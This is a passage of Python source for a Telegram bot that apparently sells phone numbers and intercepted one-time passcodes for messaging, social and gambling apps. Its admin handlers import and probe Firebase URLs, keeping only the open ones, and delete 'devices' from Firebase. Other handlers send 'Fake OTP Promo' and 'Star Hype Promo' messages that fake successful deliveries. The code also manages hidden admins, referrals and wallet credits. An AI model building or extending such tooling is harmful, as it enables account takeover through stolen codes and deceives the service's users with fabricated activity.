            f'<tg-emoji emoji-id="5409150424684982963">👥</tg-emoji> <b>Total Referrals:</b> <code>{u_refs} Referrals</code>\n'
            f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>Free Devices Today:</b> <code>{free_used}/3 used</code>\n'
            f'<tg-emoji emoji-id="5253742260054409879">✉️</tg-emoji> <b>OTPs Used Total:</b> <code>{user_data.get("otp_count", 0)}</code>\n'
            f'<tg-emoji emoji-id="5240115527120071286">🐉</tg-emoji> <b>Role           :</b> <code>{role}</code>\n'
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f'<tg-emoji emoji-id="6129805886383723340">👑</tg-emoji> <b>Admin:</b> <a href="{OWNER_CONTACT_URL}">@{OWNER_USERNAME}</a>'
        )
        await update.message.reply_text(
            prof_text,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("Contact Admin", url=OWNER_CONTACT_URL, style="primary"), InlineKeyboardButton("Redeem Key", callback_data="redeem_info", style="primary")],
                [InlineKeyboardButton("Back to Menu", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]
            ]),
            parse_mode="HTML"
        )
        return

    if (clean_lower in ("admin panel", "admin") or clean_text in ("Admin Panel", "admin") or text in ("Admin Panel", "⚡ Admin Panel", "🛡 Admin Panel", "/admin")) and (is_admin or chat_id in ADMIN_IDS):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        if is_main_bot:
            await update.message.reply_text(admin_panel_text(bot_token), reply_markup=admin_keyboard(bot_token), parse_mode="HTML")
        else:
            await update.message.reply_text(admin_panel_text(bot_token), reply_markup=admin_keyboard(bot_token), parse_mode="HTML")
        return

    if (clean_lower in ("toprefs", "/toprefs", "topreferrals", "/topreferrals", "top 10", "top10", "/top10")) and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        text_top, kb_top = build_admin_top_referrals_view(bot_token)
        await update.message.reply_text(text_top, reply_markup=kb_top, parse_mode="HTML")
        return

    if text.lower() in ("/cancel", "cancel"):
        if chat_id in pending_action:
            pending_action.pop(chat_id)
            await update.message.reply_text("✅ Action cancelled.")
        else:
            await update.message.reply_text("ℹ️ No pending action to cancel.")
        return

    # Auto add firebase if text contains firebaseio.com and sent by admin (ONLY WORKING DBS)
    if (is_admin or chat_id in ADMIN_IDS) and is_main_bot and ("firebaseio.com" in text) and chat_id not in pending_action:
        wait_m = await update.message.reply_text("⏳ Testing Firebase URLs (Only HTTP 200 working DBs will be added)...", parse_mode="HTML")
        added, skipped, dead, failed = await add_firebase_entries_async(text, save_to_txt=True)
        await save_data_async()
        msg = (
            "✅ <b>FIREBASE VALIDATED & IMPORTED</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"✅ <b>Working DBs Added:</b> {added}\n"
            f"❌ <b>Dead/Locked Skipped:</b> {dead}\n"
            f"⏭ <b>Duplicates Skipped:</b> {skipped}\n"
            f"🗄 <b>Total Working DBs:</b> {len(DATABASES)}"
        )
        await wait_m.edit_text(msg, parse_mode="HTML")
        return

    # Check if message was forwarded from a channel
    fwd_chat = None
    if getattr(update.message, "forward_from_chat", None):
        fwd_chat = update.message.forward_from_chat
    elif getattr(update.message, "forward_origin", None):
        origin = update.message.forward_origin
        if getattr(origin, "chat", None):
            fwd_chat = origin.chat

    state = pending_action.get(chat_id)
    action = state.get("action") if state else None

    if action == "set_app_ref_req" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        app_k = state.get("app_key")
        pending_action.pop(chat_id, None)
        if text.strip().lower() in ("/cancel", "cancel", "❌ cancel"):
            await update.message.reply_text("❌ Action cancelled.")
            return
        try:
            val = int(text.strip().split()[0])
            if val < 0:
                await update.message.reply_text("❌ Limit cannot be negative.")
                return
            if val == 0:
                APP_REFERRAL_REQ.pop(app_k, None)
            else:
                APP_REFERRAL_REQ[app_k] = val
            await save_data_async()
            aname = APP_NAMES.get(app_k, app_k)
            succ_t = (
                f"✅ <b>REFERRAL REQUIREMENT UPDATED!</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📱 <b>App:</b> <b>{aname}</b>\n"
                f"🎁 <b>Requirement:</b> <b>{val} Referrals per OTP</b>\n\n"
                f"<i>Users will now need {val} referrals to receive 1 OTP for {aname}.</i>"
            )
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🎁 Referral App Limits", callback_data="admin_app_ref_limits", icon_custom_emoji_id="5411231181721070461")],
                [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
            ])
            await update.message.reply_text(succ_t, reply_markup=kb, parse_mode="HTML")
            return
        except (ValueError, IndexError):
            await update.message.reply_text("❌ Invalid number. Please enter a valid integer (e.g. <code>2</code> or <code>0</code>).", parse_mode="HTML")
            return

    if action == "set_daily_free_limit" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        if text.strip().lower() in ("/cancel", "cancel", "❌ cancel"):
            await update.message.reply_text("❌ Action cancelled.")
            return
        try:
            val = int(text.strip().split()[0])
            if val <= 0:
                await update.message.reply_text("❌ Daily limit must be at least 1.")
                return
            DAILY_FREE_APP_OTP_LIMIT = val
            await save_data_async()
            succ_t = (
                f"✅ <b>DAILY FREE OTP LIMIT UPDATED!</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"🆓 <b>New Limit:</b> <b>{val} Free App OTPs per day</b>\n\n"
                f"<i>Free users can now take up to {val} free OTPs each day.</i>"
            )
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🆓 Daily Free Limit Menu", callback_data="admin_daily_free_menu", icon_custom_emoji_id="5208748315805499400")],
                [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
            ])
            await update.message.reply_text(succ_t, reply_markup=kb, parse_mode="HTML")
            return
        except (ValueError, IndexError):
            await update.message.reply_text("❌ Invalid number. Please enter a valid integer (e.g. <code>5</code>).", parse_mode="HTML")
            return

    if action == "set_otp_log_group" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        if text.strip().lower() in ("/cancel", "cancel", "❌ cancel"):
            await update.message.reply_text("❌ Action cancelled.")
            return
        try:
            val = int(text.strip().replace(" ", ""))
            OTP_LOG_GROUP_ID = val
            await save_data_async()
            succ_t = (
                f"✅ <b>PROMO &amp; OTP LOG GROUP UPDATED!</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"🎯 <b>New Target Log Group:</b> <code>{OTP_LOG_GROUP_ID}</code>\n\n"
                f"<i>All real OTP deliveries and live promos will now be broadcast to this group!</i>"
            )
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🔙 Back to Promo Hub", callback_data="admin_promo_hub", icon_custom_emoji_id="5967619945532494648")]
            ])
            await update.message.reply_text(succ_t, reply_markup=kb, parse_mode="HTML")
            return
        except Exception:
            await update.message.reply_text("❌ Invalid Group ID format. Please send a valid numeric Telegram ID (e.g. <code>-1003864910554</code>).", parse_mode="HTML")
            return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and text.startswith(("/disableapp", "/disable ")):
        parts = text.split()
        if len(parts) >= 2:
            ak = parts[1].lower().strip()
            ak_map = {"tg": "telegram", "tele": "telegram", "wa": "whatsapp", "fb": "facebook", "ig": "instagram", "insta": "instagram"}
            ak = ak_map.get(ak, ak)
            DISABLED_APPS.add(ak)
            await save_data_async()
            aname = APP_NAMES.get(ak, ak)
            await update.message.reply_text(f"🔴 Service <b>{aname}</b> is now DISABLED (Out of Stock) for users.", parse_mode="HTML")
            return
        await update.message.reply_text("Usage: <code>/disableapp &lt;app_key&gt;</code>\nExample: <code>/disableapp telegram</code>", parse_mode="HTML")
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and text.startswith(("/enableapp", "/enable ")):
        parts = text.split()
        if len(parts) >= 2:
            ak = parts[1].lower().strip()
            ak_map = {"tg": "telegram", "tele": "telegram", "wa": "whatsapp", "fb": "facebook", "ig": "instagram", "insta": "instagram"}
            ak = ak_map.get(ak, ak)
            DISABLED_APPS.discard(ak)
            await save_data_async()
            aname = APP_NAMES.get(ak, ak)
            await update.message.reply_text(f"🟢 Service <b>{aname}</b> is now ENABLED (In Stock) for users.", parse_mode="HTML")
            return
        await update.message.reply_text("Usage: <code>/enableapp &lt;app_key&gt;</code>\nExample: <code>/enableapp telegram</code>", parse_mode="HTML")
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and clean_lower in ("stock", "/stock"):
        await update.message.reply_text(admin_services_stock_text(), reply_markup=build_admin_services_stock_keyboard(), parse_mode="HTML")
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and clean_lower in ("promohub", "/promohub", "promo"):
        await update.message.reply_text(admin_promo_hub_text(), reply_markup=build_admin_promo_hub_keyboard(), parse_mode="HTML")
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and text.startswith("/setreflimit"):
        parts = text.split()
        if len(parts) >= 3:
            ak = parts[1].lower().strip()
            ak_map = {"tg": "telegram", "tele": "telegram", "wa": "whatsapp", "fb": "facebook", "ig": "instagram", "insta": "instagram"}
            ak = ak_map.get(ak, ak)
            try:
                cnt = int(parts[2])
                if cnt <= 0:
                    APP_REFERRAL_REQ.pop(ak, None)
                else:
                    APP_REFERRAL_REQ[ak] = cnt
                await save_data_async()
                await update.message.reply_text(f"✅ Set referral requirement for <b>{APP_NAMES.get(ak, ak)}</b> to <b>{cnt} Referrals per OTP</b>.", parse_mode="HTML")
                return
            except ValueError:
                pass
        await update.message.reply_text("Usage: <code>/setreflimit &lt;app_key&gt; &lt;number_of_referrals&gt;</code>\nExample: <code>/setreflimit telegram 2</code>", parse_mode="HTML")
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and text.startswith("/setfreelimit"):
        parts = text.split()
        if len(parts) >= 2:
            try:
                cnt = int(parts[1])
                if cnt > 0:
                    DAILY_FREE_APP_OTP_LIMIT = cnt
                    await save_data_async()
                    await update.message.reply_text(f"✅ Daily free app OTP limit set to <b>{cnt} OTPs/day</b>.", parse_mode="HTML")
                    return
            except ValueError:
                pass
        await update.message.reply_text("Usage: <code>/setfreelimit &lt;count&gt;</code>\nExample: <code>/setfreelimit 5</code>", parse_mode="HTML")
        return

    # Admin Custom App Command: /addapp Name | EmojiID | Keywords | Cost
    if text.startswith("/addapp ") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        raw_app_text = text.replace("/addapp", "", 1).strip()
        extracted_emoji_id = ""
        if update.message.entities:
            for ent in update.message.entities:
                if ent.type == "custom_emoji" and getattr(ent, "custom_emoji_id", None):
                    extracted_emoji_id = str(ent.custom_emoji_id)
                    break
        parts = [p.strip() for p in raw_app_text.split("|")]
        if not parts or not parts[0]:
            await update.message.reply_text("❌ Usage: <code>/addapp Name | EmojiID | Keywords | Cost</code>", parse_mode="HTML")
            return
        app_name = parts[0]
        emoji_id = parts[1] if len(parts) > 1 and parts[1] else (extracted_emoji_id or "5474348994605891991")
        if not emoji_id.isdigit() and extracted_emoji_id:
            emoji_id = extracted_emoji_id
        if not emoji_id.isdigit():
            emoji_id = "5474348994605891991"
        keywords = parts[2] if len(parts) > 2 and parts[2] else app_name.lower()
        cost_val = 0
        if len(parts) > 3:
            try: cost_val = int(parts[3])
            except ValueError: cost_val = 0
        clean_k = re.sub(r'[^a-z0-9_]', '', app_name.lower().replace(' ', '_').replace('-', '_'))
        if not clean_k: clean_k = f"app_{int(time.time())}"
        app_info = register_custom_app(key=clean_k, name=app_name, emoji_id=emoji_id, char="🎮", pattern_str=keywords, cost=cost_val)
        await save_data_async()
        await update.message.reply_text(
            f"✅ <b>Custom App '{app_name}' Added!</b>\n"
            f'<tg-emoji emoji-id="{emoji_id}">🎮</tg-emoji> Button created in Get Number menu.\n'
            f"🎯 Keywords: <code>{app_info['pattern']}</code>",
            parse_mode="HTML"
        )
        return

    # Admin Custom App Command: /delapp <key_or_name>
    if (text.startswith("/delapp ") or text.startswith("/delcustomapp ")) and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        raw_key = text.split(maxsplit=1)[1].strip().lower()
        clean_k = re.sub(r'[^a-z0-9_]', '', raw_key.replace(' ', '_').replace('-', '_'))
        target_k = clean_k if clean_k in CUSTOM_APPS else next((k for k, v in CUSTOM_APPS.items() if v["name"].lower() == raw_key.lower()), None)
        if target_k and delete_custom_app(target_k):
            await save_data_async()
            await update.message.reply_text(f"✅ Custom app <code>{target_k}</code> deleted successfully!", parse_mode="HTML")
        else:
            await update.message.reply_text(f"❌ Custom app <code>{raw_key}</code> not found.", parse_mode="HTML")
        return

    # Pending Action: admin_add_app
    if action == "admin_add_app" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        if text.strip().lower() in ("/cancel", "cancel", "❌ cancel"):
            await update.message.reply_text("❌ Cancelled.", parse_mode="HTML")
            return

        extracted_emoji_id = ""
        if update.message.entities:
            for ent in update.message.entities:
                if ent.type == "custom_emoji" and getattr(ent, "custom_emoji_id", None):
                    extracted_emoji_id = str(ent.custom_emoji_id)
                    break

        parts = [p.strip() for p in text.split("|")]
        if not parts or not parts[0]:
            await update.message.reply_text(
                "❌ <b>Invalid format!</b>\n\n"
                "Please send in this format:\n"
                "<code>App Name | Emoji ID | Keywords | Cost (optional)</code>\n\n"
                "Example:\n"
                "<code>Yono Games | 5866355487255039002 | yono, yonogames | 0</code>\n"
                "<code>Wingo | 5371073280453140645 | wingo, daman | 0</code>",
                parse_mode="HTML"
            )
            return

        app_name = parts[0]
        emoji_id = parts[1] if len(parts) > 1 and parts[1] else (extracted_emoji_id or "5474348994605891991")
        if not emoji_id.isdigit() and extracted_emoji_id:
            emoji_id = extracted_emoji_id
        if not emoji_id.isdigit():
            emoji_id = "5474348994605891991"

        keywords = parts[2] if len(parts) > 2 and parts[2] else app_name.lower()
        cost_val = 0
        if len(parts) > 3:
            try:
                cost_val = int(parts[3])
            except ValueError:
                cost_val = 0

        clean_k = re.sub(r'[^a-z0-9_]', '', app_name.lower().replace(' ', '_').replace('-', '_'))
        if not clean_k:
            clean_k = f"app_{int(time.time())}"

        app_info = register_custom_app(
            key=clean_k,
            name=app_name,
            emoji_id=emoji_id,
            char="🎮",
            pattern_str=keywords,
            cost=cost_val
        )
        await save_data_async()

        text_succ = (
            f"✅ <b>CUSTOM APP ADDED SUCCESSFULLY!</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f'<tg-emoji emoji-id="{emoji_id}">🎮</tg-emoji> <b>App Name :</b> <b>{app_info["name"]}</b>\n'
            f"🔑 <b>App Key  :</b> <code>{clean_k}</code>\n"
            f"🆔 <b>Emoji ID :</b> <code>{emoji_id}</code>\n"
            f"🎯 <b>Keywords :</b> <code>{app_info['pattern']}</code>\n"
            f"💎 <b>Cost     :</b> {cost_val} Credits\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"<i>Button has been automatically added to 'Get Number' menu with live OTP forwarding!</i>"
        )
        kb_succ = InlineKeyboardMarkup([
            [InlineKeyboardButton("Test / Get Number", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")],
            [InlineKeyboardButton("Custom Apps List", callback_data="admin_list_apps", icon_custom_emoji_id="5208573502046610594"),
             InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
        ])
        await update.message.reply_text(text_succ, reply_markup=kb_succ, parse_mode="HTML")
        return

    # Premium Broadcast Handler — supports text, premium emojis, photos, videos, docs, forwards
    if action == "broadcast_msg" and (is_admin or chat_id in ADMIN_IDS):
        pending_action.pop(chat_id, None)
        if text.strip().lower() in ("/cancel", "cancel", "❌ cancel"):
            await update.message.reply_text("❌ <b>Broadcast cancelled.</b>", parse_mode="HTML")
            return

        await execute_broadcast(chat_id, update.message, ctx.bot, is_main_bot=is_main_bot, bot_token=bot_token)
        return

    # Fake OTP Promo Target User ID Handler
    if action == "fake_otp_userid" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        app_key = state.get("app_key", "telegram")
        app_name = state.get("app_name", "Telegram")
        pending_action.pop(chat_id, None)
        if text.strip().lower() in ("/cancel", "cancel", "❌ cancel"):
            await update.message.reply_text("❌ <b>Fake OTP Promo cancelled.</b>", parse_mode="HTML")
            return

        ok, res_text = await execute_fake_otp_promo(ctx.bot, chat_id, app_key, app_name, text)
        kb_done = InlineKeyboardMarkup([
            [InlineKeyboardButton("Send Another Promo", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5215565820473684787")],
            [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
        ])
        await update.message.reply_text(res_text, reply_markup=kb_done, parse_mode="HTML", link_preview_options=LinkPreviewOptions(is_disabled=True))
        return

    # Star Hype Promo Target User ID Handler
    if action == "fake_hype_userid" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        if text.strip().lower() in ("/cancel", "cancel", "❌ cancel"):
            await update.message.reply_text("❌ <b>Star Hype Promo cancelled.</b>", parse_mode="HTML")
            return

        ok, res_text = await execute_fake_hype_promo(ctx.bot, chat_id, text, stars_count=10)
        kb_done = InlineKeyboardMarkup([
            [InlineKeyboardButton("Send Another Promo", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5215565820473684787")],
            [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
        ])
        await update.message.reply_text(res_text, reply_markup=kb_done, parse_mode="HTML", link_preview_options=LinkPreviewOptions(is_disabled=True))
        return

    # Auto add channel if sent by admin with channel format OR if pending action is force join
    if (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
        if fwd_chat and action in ("fj_add_public", "fj_add_private", "fj_add_auto"):
            pending_action.pop(chat_id, None)
            ok, reply = await add_channel_auto("", chat_id, ctx.bot, fwd_chat=fwd_chat)
            await update.message.reply_text(reply, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Force Join Menu", callback_data="admin_force_join")]]), parse_mode="HTML")
            return

        is_channel_format = (
            ("-100" in text)
            or ("t.me/+" in text)
            or ("t.me/joinchat" in text)
            or ("|" in text and ("@" in text or "t.me" in text or "-100" in text))
            or (text.startswith("@") and " " not in text)
            or ("t.me/" in text and " " not in text)
            or (text.lstrip("-").isdigit() and text.startswith("-100"))
        )
        if is_channel_format or action in ("fj_add_public", "fj_add_private", "fj_add_auto"):
            pending_action.pop(chat_id, None)
            pref = "private" if action == "fj_add_private" else ("public" if action == "fj_add_public" else None)
            ok, reply = await add_channel_auto(text, chat_id, ctx.bot, prefer_type=pref)
            await update.message.reply_text(reply, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Force Join Menu", callback_data="admin_force_join")]]), parse_mode="HTML")
            return

    if not state: return

    if action == "feedback_photo":
        if update.message.photo:
            photo = update.message.photo[-1]
            pending_feedback[chat_id] = {
                "photo_file_id": photo.file_id,
                "user_name": update.effective_user.first_name if update.effective_user else "User",
                "user_id": chat_id,
                "username": update.effective_user.username or "" if update.effective_user else ""
            }
            pending_action[chat_id] = {"action": "feedback_text"}
            await update.message.reply_text(
                "✅ <b>Photo received!</b>\n\n"
                "Now type and send your <b>feedback text / review</b>:",
                parse_mode="HTML"
            )
        else:
            await update.message.reply_text(
                "⚠️ Please send a <b>photo / screenshot</b> as proof, or send /cancel.",
                parse_mode="HTML"
            )
        return

    if action == "feedback_text":
        fb_data = pending_feedback.pop(chat_id, None)
        pending_action.pop(chat_id, None)
        if not fb_data:
            await update.message.reply_text("❌ Session expired. Please send feedback again.")
            return

        user_name = fb_data.get("user_name", "User")
        u_id = fb_data.get("user_id", chat_id)
        photo_id = fb_data.get("photo_file_id")
        feedback_content = text

        review_caption = (
            f'<tg-emoji emoji-id="5967731730646308436">👍</tg-emoji> <b>COMMUNITY FEEDBACK &amp; PROOF</b>\n'
            f"━━━━━━━━━━━━━━━━━━\n"
            f'<tg-emoji emoji-id="6219882697884436514">🐋</tg-emoji> <b>From:</b> {html.escape(user_name)}\n'
            f'<tg-emoji emoji-id="5206473031110631274">🔎</tg-emoji> <b>User ID:</b> <code>{u_id}</code>\n'
            f'<tg-emoji emoji-id="5296258510684712098">💬</tg-emoji> <b>Feedback:</b>\n'
            f"{html.escape(feedback_content)}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f'<tg-emoji emoji-id="5474375236856096264">🤖</tg-emoji> <b>Verified via:</b> @{BOT_USERNAME}'
        )

        PENDING_FEEDBACKS[str(u_id)] = {
            "user_id": u_id,
            "user_name": user_name,
            "photo_id": photo_id,
            "photo_file_id": photo_id,
            "caption": review_caption,
            "review_caption": review_caption,
            "content": feedback_content,
            "status": "pending"
        }
        await save_data_async()

        admin_markup = InlineKeyboardMarkup([
            [InlineKeyboardButton("Approve & Send to Group", callback_data=f"fb_approve:{u_id}")],
            [InlineKeyboardButton("Reject", callback_data=f"fb_reject:{u_id}")]
        ])

        for aid in ADMIN_IDS:
            try:
                await ctx.bot.send_photo(
                    chat_id=aid,
                    photo=photo_id,
                    caption=f"🔔 <b>NEW FEEDBACK FOR APPROVAL:</b>\n\n{review_caption}",
                    reply_markup=admin_markup,
                    parse_mode="HTML"
                )
            except Exception as e:
                tlog(f"Failed to send feedback to admin {aid}: {e}")

        await update.message.reply_text(
            f'<tg-emoji emoji-id="5967731730646308436">👍</tg-emoji> <b>Feedback submitted successfully!</b>\n\n'
            f"It will be reviewed by admin and posted to community proof channel upon approval. Thank you!",
            parse_mode="HTML"
        )
        return

    if action == "delete_device" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        target_dev_id = text.replace("/deldevice", "").strip()
        if not target_dev_id:
            await update.message.reply_text("❌ Please provide a valid Device ID.")
            return
        wait_m = await update.message.reply_text("⏳ <i>Deleting device from Firebase and system...</i>", parse_mode="HTML")
        ok, msg = await delete_device_by_id(target_dev_id)
        try: await wait_m.delete()
        except: pass
        await update.message.reply_text(f"✅ <b>Device Deleted:</b>\n{msg}", parse_mode="HTML")
        return

    if action == "redeem_key":
        pending_action.pop(chat_id, None)
        if any(c in text for c in ("@", "|", "t.me", "http://", "https://")) or text.startswith("/"):
            await update.message.reply_text("❌ <b>Invalid Key format!</b> Please enter a valid redeem key.", parse_mode="HTML")
            return
        await process_redeem(update, ctx, text)
        return

    if action == "admin_keygen" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        parts = text.split()
        if parts:
            try:
                rupees = int(parts[0])
                mu = int(parts[1]) if len(parts) > 1 else 1
                if rupees > 0 and mu >= 1:
                    k = create_key_record(chat_id, rupees, mu)
                    await save_data_async()
                    await update.message.reply_text(
                        "✅ <b>KEY GENERATED SUCCESSFULLY</b>\n"
                        "━━━━━━━━━━━━━━━━━━\n"
                        f"🔑 <b>Key:</b> <code>{k}</code>\n"
                        f"💰 <b>Rupees Value:</b> ₹{rupees}\n"
                        f"👥 <b>Max Users:</b> {mu}\n\n"
                        f"Send to user:\n<code>/redeem {k}</code>",
                        parse_mode="HTML"
                    )
                    return
            except ValueError:
                pass
        await update.message.reply_text("❌ Invalid format. Example: <code>50</code> or <code>50 100</code>", parse_mode="HTML")
        return

    if action == "give_rupees" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        parts = text.split()
        if len(parts) >= 2:
            try:
                target_id = int(parts[0])
                amount = int(parts[1])
                if target_id not in all_users:
                    await update.message.reply_text("❌ User not found in bot database. Please ask the user to /start first.")
                    return
                all_users[target_id]["coins"] = max(0, all_users[target_id].get("coins", 0) + amount)
                await save_data_async()
                sign = f"+₹{amount}" if amount >= 0 else f"-₹{abs(amount)}"
                await update.message.reply_text(
                    f"✅ <b>Rupees Updated!</b>\n"
                    f"👤 User: <code>{target_id}</code>\n"
                    f"💸 Change: {sign}\n"
                    f"💰 New Balance: ₹{all_users[target_id]['coins']}",
                    parse_mode="HTML"
                )
                try:
                    await ctx.bot.send_message(
                        target_id,
                        f"🎁 <b>Admin credited {sign} to your wallet!</b>\n"
                        f"💰 <b>Total Wallet Balance:</b> ₹{all_users[target_id]['coins']}",
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
                return
            except ValueError:
                pass
        await update.message.reply_text("❌ Invalid format. Example: <code>6390225218 100</code>", parse_mode="HTML")
        return

    if action == "clear_credit" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        parts = text.split()
        if parts:
            try:
                target_id = int(parts[0])
                if target_id not in all_users:
                    await update.message.reply_text("❌ User not found in bot database.")
                    return
                old_bal = all_users[target_id].get("coins", 0)
                all_users[target_id]["coins"] = 0
                await save_data_async()
                await update.message.reply_text(
                    f"✅ <b>Credit Khatam / Cleared!</b>\n"
                    f"👤 User: <code>{target_id}</code>\n"
                    f"💰 Old Balance: ₹{old_bal}\n"
                    f"💰 New Balance: ₹0",
                    parse_mode="HTML"
                )
                try:
                    await ctx.bot.send_message(
                        target_id,
                        "⚠️ <b>Your wallet balance has been reset to ₹0 by Admin.</b>",
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
                return
            except ValueError:
                pass
        await update.message.reply_text("❌ Invalid format. Send target User ID. Example: <code>6390225218</code>", parse_mode="HTML")
        return

    if action == "clear_user_ref" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        parts = text.split()
        if parts:
            try:
                target_id = int(parts[0])
                u_rec = all_users.get(target_id) or all_users.get(str(target_id))
                if not u_rec:
                    await update.message.reply_text("❌ User not found in bot database.")
                    return
                old_refs = u_rec.get("referrals", 0)
                u_rec["referrals"] = 0
                await save_data_async()
                await update.message.reply_text(
                    f"✅ <b>Referrals Cleared / Removed!</b>\n"
                    f"👤 User: <code>{target_id}</code>\n"
                    f"🎁 Old Referrals: <code>{old_refs}</code>\n"
                    f"🎁 New Referrals: <code>0</code>",
                    parse_mode="HTML"
                )
                text_card, kb_card = render_admin_user_card(target_id)
                await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")
                return
            except ValueError:
                pass
        await update.message.reply_text("❌ Invalid format. Send target User ID. Example: <code>8398664030</code>", parse_mode="HTML")
        return

    if action == "search_user_id" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        raw = text.strip()
        target_id = None
        if raw.isdigit():
            target_id = int(raw)
        else:
            clean_u = raw.lstrip("@").lower().strip()
            for uid_cand, u_cand in users_db.items():
                if str(u_cand.get("username", "")).lower() == clean_u:
                    target_id = int(uid_cand)
                    break
            if not target_id:
                m = re.search(r"\d+", raw)
                if m:
                    target_id = int(m.group(0))
        if not target_id:
            await update.message.reply_text("❌ <b>User Not Found!</b>\nPlease enter a valid numeric Telegram User ID (e.g. <code>8398664030</code>) or username (e.g. <code>@username</code>).", parse_mode="HTML")
            return
        text_card, kb_card = render_admin_user_card(target_id)
        await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")
        return

    if action == "set_user_ref" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        t_info = pending_action.pop(chat_id, {})
        target_id = t_info.get("target_id")
        raw = text.strip()
        m = re.search(r"\d+", raw)
        if not m or target_id is None:
            await update.message.reply_text("❌ Please enter a valid number for referrals.")
            return
        new_cnt = int(m.group(0))
        target_id = int(target_id)
        u_rec = all_users.get(target_id) or all_users.get(str(target_id))
        if not u_rec:
            await update.message.reply_text("❌ User not found in database.")
            return
        old_cnt = u_rec.get("referrals", 0)
        u_rec["referrals"] = new_cnt
        await save_data_async()
        await update.message.reply_text(
            f"✅ <b>Referrals Updated!</b>\n"
            f"👤 User: <code>{target_id}</code>\n"
            f"🎁 Old: <code>{old_cnt}</code> | New: <code>{new_cnt} Referrals</code>",
            parse_mode="HTML"
        )
        text_card, kb_card = render_admin_user_card(target_id)
        await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")
        return

    if action == "set_user_credit" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        t_info = pending_action.pop(chat_id, {})
        target_id = t_info.get("target_id")
        raw = text.strip()
        m = re.search(r"\d+", raw)
        if not m or target_id is None:
            await update.message.reply_text("❌ Please enter a valid number for credits.")
            return
        new_coins = int(m.group(0))
        target_id = int(target_id)
        u_rec = all_users.get(target_id) or all_users.get(str(target_id))
        if not u_rec:
            await update.message.reply_text("❌ User not found in database.")
            return
        old_coins = u_rec.get("coins", 0)
        u_rec["coins"] = new_coins
        await save_data_async()
        await update.message.reply_text(
            f"✅ <b>Credits Updated!</b>\n"
            f"👤 User: <code>{target_id}</code>\n"
            f"💰 Old: <code>{old_coins}</code> | New: <code>{new_coins} Credits</code>",
            parse_mode="HTML"
        )
        text_card, kb_card = render_admin_user_card(target_id)
        await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")
        return

